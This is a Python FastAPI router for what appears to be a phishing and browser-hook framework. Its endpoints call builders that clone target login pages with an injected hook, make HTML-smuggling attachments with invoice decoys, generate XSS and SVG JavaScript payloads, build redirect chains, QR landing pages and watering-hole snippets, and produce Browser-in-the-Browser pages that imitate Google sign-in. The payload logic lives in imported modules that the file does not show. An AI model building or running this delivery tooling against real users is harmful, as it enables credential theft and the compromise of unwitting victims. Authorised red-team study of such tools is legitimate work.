"""Delivery engine API — generate payloads via delivery builders."""

from __future__ import annotations

import ipaddress
import logging
import os
import socket
from pathlib import Path
from urllib.parse import urlparse

import httpx
from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from server.config import get_settings

logger = logging.getLogger(__name__)

router = APIRouter(prefix="/builders", tags=["builders"])

settings = get_settings()

DIST_DIR = Path(settings.BASE_DIR) / "delivery" / "dist"


class BuildRequest(BaseModel):
    hook_url: str
    obfuscation: int = 1
    params: dict = {}


class BuildResponse(BaseModel):
    builder: str
    output_path: str | None = None
    output_content: str | None = None
    download_url: str | None = None
    size: int = 0
    artifacts: list[dict] = []


def _ensure_dist():
    DIST_DIR.mkdir(parents=True, exist_ok=True)


def _download_url(path: str) -> str | None:
    try:
        rel = Path(path).relative_to(DIST_DIR)
        return f"/d/{rel}"
    except (ValueError, TypeError):
        return None


def _outdir(name: str) -> str:
    d = str(DIST_DIR / name)
    os.makedirs(d, exist_ok=True)
    return d


def _validate_target_url(url: str) -> None:
    """Reject URLs targeting private/internal networks (SSRF protection)."""
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"):
        raise HTTPException(400, "Invalid URL scheme — only http/https allowed")
    hostname = parsed.hostname
    if not hostname:
        raise HTTPException(400, "Invalid URL — no hostname")
    try:
        for family, _, _, _, addr in socket.getaddrinfo(hostname, None):
            ip = ipaddress.ip_address(addr[0])
            if ip.is_private or ip.is_loopback or ip.is_reserved or ip.is_link_local:
                raise HTTPException(403, "Target URL resolves to a private/internal address")
    except socket.gaierror:
        raise HTTPException(422, f"Cannot resolve hostname: {hostname}")


def _read_output(path: str, max_len: int = 50000) -> str:
    """Read the generated file content for the response."""
    try:
        return Path(path).read_text(encoding="utf-8", errors="replace")[:max_len]
    except Exception:
        return ""


@router.get("")
async def list_builders():
    builders = [
        {"name": "phishing", "description": "Clone target page and inject hook"},
        {"name": "html_smuggling", "description": "HTML attachment with smuggled JS payload"},
        {"name": "xss_payload", "description": "XSS payloads with encoding chains"},
        {"name": "svg_payload", "description": "SVG files with embedded JavaScript"},
        {"name": "redirect_chain", "description": "Multi-hop redirect chains"},
        {"name": "qr_generator", "description": "QR codes pointing to hook landing page"},
        {"name": "watering_hole", "description": "Minimal JS snippets for site injection"},
        {"name": "bitb_builder", "description": "Browser-in-the-Browser attack pages"},
    ]
    return {"builders": builders, "total": len(builders)}


@router.post("/phishing", response_model=BuildResponse)
async def build_phishing(body: BuildRequest):
    from delivery.builders.phishing import PhishingBuilder

    _ensure_dist()
    target_url = body.params.get("target_url")
    if not target_url:
        raise HTTPException(400, "target_url is required in params")
    _validate_target_url(target_url)

    builder = PhishingBuilder()
    try:
        result = await builder.build(
            target_url=target_url,
            hook_url=body.hook_url,
            output_dir=_outdir("phishing"),
            options={
                "inline_assets": body.params.get("inline_assets", False),
                "obfuscate_hook": body.obfuscation > 1,
            },
        )
    except httpx.HTTPStatusError as exc:
        raise HTTPException(502, f"Target returned HTTP {exc.response.status_code}")
    except (httpx.ConnectError, httpx.ConnectTimeout) as exc:
        raise HTTPException(422, f"Cannot reach target URL: {target_url}")
    except httpx.TimeoutException:
        raise HTTPException(504, f"Target URL timed out: {target_url}")
    except Exception:
        logger.exception("Phishing build failed for %s", target_url)
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="phishing",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
    )


@router.post("/html_smuggling", response_model=BuildResponse)
async def build_html_smuggling(body: BuildRequest):
    from delivery.builders.html_smuggling import HtmlSmugglingBuilder

    _ensure_dist()
    builder = HtmlSmugglingBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=_outdir("html_smuggling"),
            options={
                "decoy_template": body.params.get("decoy_template") or "invoice",
                "filename": body.params.get("filename") or "document.html",
            },
        )
    except Exception:
        logger.exception("HTML smuggling build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="html_smuggling",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
    )


@router.post("/xss_payload", response_model=BuildResponse)
async def build_xss_payload(body: BuildRequest):
    from delivery.builders.xss_payload import XssPayloadBuilder

    _ensure_dist()
    builder = XssPayloadBuilder()
    ctx = body.params.get("context")
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=_outdir("xss"),
            options={
                "variant": body.params.get("variant") or "all",
                "encoding_chain": body.params.get("encoding_chain") or None,
                "context": ctx if ctx and ctx != "none" else None,
            },
        )
    except Exception:
        logger.exception("XSS payload build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="xss_payload",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
    )


@router.post("/svg_payload", response_model=BuildResponse)
async def build_svg_payload(body: BuildRequest):
    from delivery.builders.svg_payload import SvgPayloadBuilder

    _ensure_dist()
    builder = SvgPayloadBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=_outdir("svg"),
            options={
                "svg_template": body.params.get("svg_template") or "chart",
                "obfuscation_level": body.obfuscation,
            },
        )
    except Exception:
        logger.exception("SVG payload build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="svg_payload",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
    )


@router.post("/redirect_chain", response_model=BuildResponse)
async def build_redirect_chain(body: BuildRequest):
    from uuid import uuid4
    from delivery.builders.redirect_chain import RedirectChainBuilder

    _ensure_dist()
    build_id = uuid4().hex[:10]
    outdir = _outdir(f"redirect/{build_id}")

    builder = RedirectChainBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=outdir,
            options={
                "hops": body.params.get("hops", 3),
                "domains": body.params.get("domains", []),
            },
        )
    except Exception:
        logger.exception("Redirect chain build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="redirect_chain",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
        artifacts=[{"chain": result.get("chain", [])}],
    )


@router.post("/qr_generator", response_model=BuildResponse)
async def build_qr(body: BuildRequest):
    from uuid import uuid4
    from urllib.parse import urlparse
    from delivery.builders.qr_generator import QrGeneratorBuilder

    _ensure_dist()
    build_id = uuid4().hex[:10]
    outdir = _outdir(f"qr/{build_id}")

    parsed = urlparse(body.hook_url)
    c2_base = f"{parsed.scheme}://{parsed.netloc}"
    landing_url = body.params.get("landing_url") or f"{c2_base}/d/qr/{build_id}/landing.html"

    builder = QrGeneratorBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=outdir,
            options={
                "landing_template": body.params.get("landing_template") or "wifi",
                "landing_url": landing_url,
                "logo_url": body.params.get("logo_url"),
            },
        )
    except Exception:
        logger.exception("QR generator build failed")
        raise HTTPException(500, "Build failed — check server logs")

    qr_out = result.get("output", "")
    landing_path = result.get("landing_page", "")
    landing_content = _read_output(landing_path) if landing_path else ""
    qr_download = _download_url(qr_out)
    return BuildResponse(
        builder="qr_generator",
        output_path=qr_out,
        output_content=landing_content,
        download_url=qr_download,
        size=result.get("size", 0),
        artifacts=[
            {"type": "qr_image", "download_url": qr_download or ""},
            {"type": "landing_page", "download_url": _download_url(landing_path) or ""},
            {"type": "landing_url", "url": landing_url},
        ],
    )


@router.post("/watering_hole", response_model=BuildResponse)
async def build_watering_hole(body: BuildRequest):
    from delivery.builders.watering_hole import WateringHoleBuilder

    _ensure_dist()
    builder = WateringHoleBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=_outdir("watering_hole"),
            options={
                "variant": body.params.get("variant") or "all",
                "obfuscation_level": body.obfuscation,
            },
        )
    except Exception:
        logger.exception("Watering hole build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="watering_hole",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", result.get("max_size", 0)),
    )


@router.post("/bitb_builder", response_model=BuildResponse)
async def build_bitb(body: BuildRequest):
    from delivery.builders.bitb_builder import BitbBuilder

    _ensure_dist()
    builder = BitbBuilder()
    try:
        result = await builder.build(
            hook_url=body.hook_url,
            output_dir=_outdir("bitb"),
            options={
                "template": body.params.get("template") or "google",
                "target_url": body.params.get("target_url") or "https://accounts.google.com",
            },
        )
    except Exception:
        logger.exception("BitB build failed")
        raise HTTPException(500, "Build failed — check server logs")

    out = result.get("output", "")
    return BuildResponse(
        builder="bitb_builder",
        output_path=out,
        output_content=_read_output(out),
        download_url=_download_url(out),
        size=result.get("size", 0),
    )
